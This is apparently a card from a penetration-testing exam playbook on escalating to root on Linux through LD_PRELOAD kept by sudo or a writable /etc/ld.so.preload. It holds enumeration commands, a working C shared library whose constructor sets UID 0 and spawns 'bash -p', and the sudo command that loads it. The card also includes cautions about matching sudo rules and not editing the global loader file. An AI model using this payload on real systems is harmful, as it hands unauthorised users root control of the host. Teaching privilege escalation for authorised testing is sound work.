# LPRIV-18. LD_PRELOAD through sudo or a loader file

**Run this when:** `sudo -l` keeps `LD_PRELOAD` in `env_keep`, or `/etc/ld.so.preload` is writable.

**Optional.** Safe to skip under exam time pressure.

## Confirm the preload path

LD_PRELOAD in sudo, preload writable:

```bash
sudo -n -l 2>/dev/null
grep -R 'LD_PRELOAD' /etc/sudoers /etc/sudoers.d 2>/dev/null
ls -l /etc/ld.so.preload 2>/dev/null
```

**Look for:** an exact allowed sudo command that retains `LD_PRELOAD`, or a writable global preload file with a proved higher-privilege consumer. A sudo rule still has to permit the exact invocation; the variable's name alone is not execution.

## Use one matching constructor library

**If found:** use the sudo branch only when the full rule, run-as identity, loader behavior, and cleanup have passed [LPRIV-14](./lpriv-14). The command below is for that matched branch; replace every placeholder with observed values:

Root-raising constructor library:

```bash
cat > /tmp/owb.c <<'EOF'
#include <unistd.h>
__attribute__((constructor)) void p(void){ setuid(0); setgid(0); execl("/bin/bash","bash","-p",NULL); }
EOF
gcc -shared -fPIC -o /tmp/owb.so /tmp/owb.c
sudo LD_PRELOAD=/tmp/owb.so <ALLOWED_COMMAND>
```

If `gcc` is absent on the target, build the `.so` on Kali for the same architecture and upload it with [XFER-01](./xfer-01).

Do not write `/etc/ld.so.preload` based on writability alone. A global loader change affects unrelated processes and needs an independently verified consumer and recovery path.

## Next by result

| Result | Next |
| --- | --- |
| Exact sudo rule preserves the variable and permits a matched command | [LPRIV-14](./lpriv-14) for the reversible execution plan; a verified new identity goes to [LPRIV-15](./lpriv-15). |
| Global preload path is writable, but consumer or recovery is unknown | [LPRIV-07](./lpriv-07) for the consumer; do not edit the loader file. |
| Variable is stripped, rule does not match, or the loader refuses the library | Keep the denial and return to [LPRIV-03](./lpriv-03) or another observed lead. |
